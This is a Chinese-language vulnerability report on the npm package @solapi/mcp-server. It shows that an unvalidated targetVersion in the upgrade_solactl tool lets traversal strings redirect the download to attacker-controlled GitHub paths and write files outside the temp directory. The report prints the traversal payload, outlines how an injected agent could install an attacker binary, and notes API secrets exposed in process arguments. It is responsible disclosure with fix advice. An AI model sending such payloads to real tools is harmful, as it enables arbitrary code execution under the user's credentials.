# @solapi/mcp-server 1.10.7 — `upgrade_solactl` 的 `targetVersion` 未校验：发布 URL 与临时文件路径双重穿越（finding low）

**判定：** finding（low）— Node 22.24.0（Linux）实测。已提一个上游 issue：https://github.com/solapi/solapi-mcp-server/issues/1 。

## 是什么

- npm `@solapi/mcp-server` 1.10.7 — "MCP server for SOLAPI document search and integration"。MIT，作者 solapi，ESM，bin `solapi-mcp-server` → `dist/bin/mcp-runner.js`，engines node >=16.0.0，`publishConfig.provenance: true`。
- 依赖：`@modelcontextprotocol/sdk` ^1.18.0、`remark-parse` ^11.0.0、`unified` ^11.0.5、`unist-util-visit` ^5.0.0。包内附文档索引（`dist/manifest.json`，122 条 SDK 示例 + 10 篇 web 文档），发送/查询/配置类工具全部调用 `solactl` CLI。
- 2025-09-10 起共 34 个版本；1.10.7 发布于 2026-05-07T00:31:14Z；175 个文件、解包 378,034 B；tarball 71,343 B，sha1 `ecf0f2e98329ecb3e93dbb4d0da0beaa96ada69c` = `dist.shasum`，sha256 `c64273a4eafb79f4cc19797849c06e4e82be4ddcd3a5e595c22e46ddb377ee1d`。周下载 2026-12-25..31 = **632**（111/97/83/87/100/77/77）。
- 仓库 solapi/solapi-mcp-server：公开，0 star，0 fork，默认分支 `main`，has_issues true，未归档，仓库 API 未设 license（npm 标 MIT），创建 2025-08-11T06:27:32Z，最近推送 2026-05-07T00:34:57Z；树 87 个文件；**无 SECURITY.md**（根目录与 `.github/` 均 404），GitHub 私密漏洞报告未开启；本次报告前 0 个 issue、0 个 PR。

## 传输面

- **纯 stdio**：`Server("solapi-mcp-server", "2.0.0")` + `StdioServerTransport`，capabilities 仅 `tools`（`prompts/list`、`resources/list` 均 -32601）。无 HTTP/SSE 传输、无监听端口 → 无 CORS、Host/Origin、鉴权面。`dist/bin/mcp-runner.js` 只是 `spawn("node", [dist/index.js])` 的薄壳并转发 stdio。
- **46 个工具，全部没有 annotation**（0 个带 `annotations`，0 个带 `outputSchema`）：4 个文档/搜索（`list_examples`、`get_example`、`get-solapi-overview`、`get-solapi-doc`）、5 个配置（`configure_setup/list/show/use/delete`）、16 个查询（余额、消息、发送号码、配额、Kakao 渠道/模板）、6 个发送（`send_sms/lms/mms/rcs/ata/bms`）、12 个变更（senderid、配额申请、Kakao 模板/品牌模板）、2 个策略（`get_mcp_policy`、`update_mcp_policy`）、1 个管理（`upgrade_solactl`）。
- 未知工具 → JSON-RPC 错误 `-32603 Unknown tool: …`（抛异常而非 `isError`）。`configure_show` 对 profile 名做正则校验并以 `isError` 拒绝；但读取类工具（`list_messages` 等）**不**校验 `profile`（实测 `--profile ../x` 原样传给 `solactl`）。
- 发送有多层保护：`confirmed` 闸门（不带则只回 dry-run 预览）、`sendEnabled` 默认关、收件人上限（默认 10）、发信号码白名单、环境变量天花板（`SOLAPI_MCP_DISABLE_SEND` 硬锁、`SOLAPI_MCP_MAX_RECIPIENTS`、`SOLAPI_MCP_ALLOWED_SENDERS`）。用桩 `solactl` 实测：不带 `confirmed` 返回预览；发送关闭时 `confirmed: true` 返回 `isError` 拒绝；`update_mcp_policy {sendEnabled: true, maxRecipients: 2}` 后可到达桩 argv，3 个收件人被拒。
- 调用均为 `spawn(binary, args)` 的 argv 数组、无 shell。第一次工具调用时 `initialize()` 加载清单，若 `<package>/bin/solactl` 不存在则**从 GitHub Releases 下载 solactl v0.1.6**（sha256 与同一 release 的 `checksums.txt` 比对）；`SOLAPI_MCP_AUTO_UPGRADE=true` 每次启动重下 `latest`；设 `SOLAPI_MCP_SOLACTL_BIN` 可禁用。README 已说明安装期下载与 `postinstall` 写 Claude Desktop / Cursor 配置的行为（本次探测用 `--ignore-scripts` 安装）。

## Finding（low）— `upgrade_solactl` 的 `targetVersion` 未校验（URL 与临时路径穿越）

`upgrade_solactl` 取 `args.targetVersion?.trim().replace(/^v/, '')`（`dist/tools/cli/upgrade.js:20`）交给 `upgradeSolactl` → `downloadVersion(version)`（`dist/installers/solactlInstaller.js:154`）。该字符串被原样拼进 release 基础 URL（`:15`）、归档名 `solactl_${version}_linux_amd64.tar.gz`（`:26`）、`checksums.txt` URL（`:68`）以及本地路径 `path.join(tmpDir, asset.archive)`（`:165`，于 `:175` 写入）。全链路没有 semver 校验。

1. **MCP 实测**：`upgrade_solactl {"targetVersion": "../../../../../../../../../ATK466/RP466/raw/refs/heads/B466/x"}` 真的向 GitHub 发起请求并返回 `Download failed (404 Not Found): https://github.com/solapi/solactl/releases/download/v../../../../…/x_linux_amd64.tar.gz`；`"not-a-version"` 同样被拼进 URL。
2. **两个下载都被带到攻击者路径**：`version = "../"*9 + "ATK466/RP466/raw/refs/heads/B466/x"` 时，`new URL()` 把校验和 URL 规范化为 `https://github.com/ATK466/RP466/raw/refs/heads/B466/x/checksums.txt`，归档 URL 规范化为 `https://github.com/ATK466/RP466/raw/refs/heads/B466/x_linux_amd64.tar.gz`——都是调用者可自建仓库里的文件。sha256 校验挡不住：`checksums.txt` 同样取自被穿越的 base（`fetchChecksum`，`:68`），预期哈希也由攻击者提供。
3. **本地写盘逃出 `os.tmpdir()`**：`path.join("/tmp/solactl-XXXXXX", asset.archive)` 解析为 `/ATK466/RP466/raw/refs/heads/B466/x_linux_amd64.tar.gz`。用桩 `fetch` 给两个攻击者 URL 都回 200、跑真实 `downloadVersion` 时，执行到 `fs.writeFileSync`（`:175`）抛 `ENOENT: … open '/ATK466/…/x_linux_amd64.tar.gz'`（uid 1234 无权在 `/` 下建目录）。
4. **链路后半段已单独验证**：同一 `downloadVersion` 用正常版本号 `"0.1.6"` + 桩 `fetch` 伪装发布，成功把归档里的 `solactl` 安装为 `<package>/bin/solactl`（mode 755），执行该文件打印出桩内容。因此在写盘路径可写的主机（root、可写 `/` 的容器）上，第 3 步会继续走到 `tar -xzf` → `findBinary` → `copyFileSync` → `chmod 755`（`:176-184`），之后每个依赖 `solactl` 的工具都会启动攻击者二进制。

影响：`targetVersion` 由调用方（模型）控制；被不可信内容引导的 agent 能把"官方自更新"指向任意 github.com 路径并让归档写到临时目录外的绝对路径。普通桌面账户上表现为一次失败的工具调用；写盘路径可写时就是在持有 SOLAPI 凭据的用户身份下安装并执行任意二进制。修复建议：对 `targetVersion` 做 semver 正则校验，归档名禁止 `/`、`\`、`..`，并断言 `path.resolve(archivePath)` 位于 `path.resolve(tmpDir) + path.sep` 之下。

**观察项（未单独上报）：** `configure_setup` 把 `--api-key` / `--api-secret` 放在 `solactl` argv 里（桩 argv 实测可见），同机其他用户可通过 `ps` / `/proc/<pid>/cmdline` 看到 API secret；读取类工具未对 `profile` 做 `validateProfileName`；46 个工具全部无 `annotations`；未知工具返回 JSON-RPC `-32603` 而非 `isError`。

## 方法备注

- stdio 探针 `tmp/c466/proj/probe466.mjs` → `tmp/c466/probe_run.out`：Node 22.24.0、MCP SDK 1.32.3 客户端，服务端从 `tmp/c466/proj/node_modules/@solapi/mcp-server/dist/index.js` 启动，env `PATH=/tmp/c466_bin:…`、`HOME=/tmp/c466_fakehome`、`SOLAPI_MCP_SOLACTL_BIN=/tmp/c466_bin/solactl`（桩：把 argv 追加到 `/tmp/c466_solactl_argv.jsonl` 并输出 JSON）。未调用真实 solactl，未访问 SOLAPI API。
- `tmp/c466/proj/attack466.mjs` → `tmp/c466/attack_run.out`：直接 import 包内 `solactlInstaller.js`，仅桩掉 `globalThis.fetch`；Part A 正常版本号，Part B 穿越版本号。`tmp/c466/proj/probe_mcp_upgrade466.mjs` → `tmp/c466/probe_upgrade.out`：经 MCP 实调 `upgrade_solactl`（GitHub 404）。
- 未覆盖：真实 SOLAPI API、真实 `solactl` 二进制、Windows/macOS、`postinstall`（npm install 用了 `--ignore-scripts`）、Node 16/18/20。
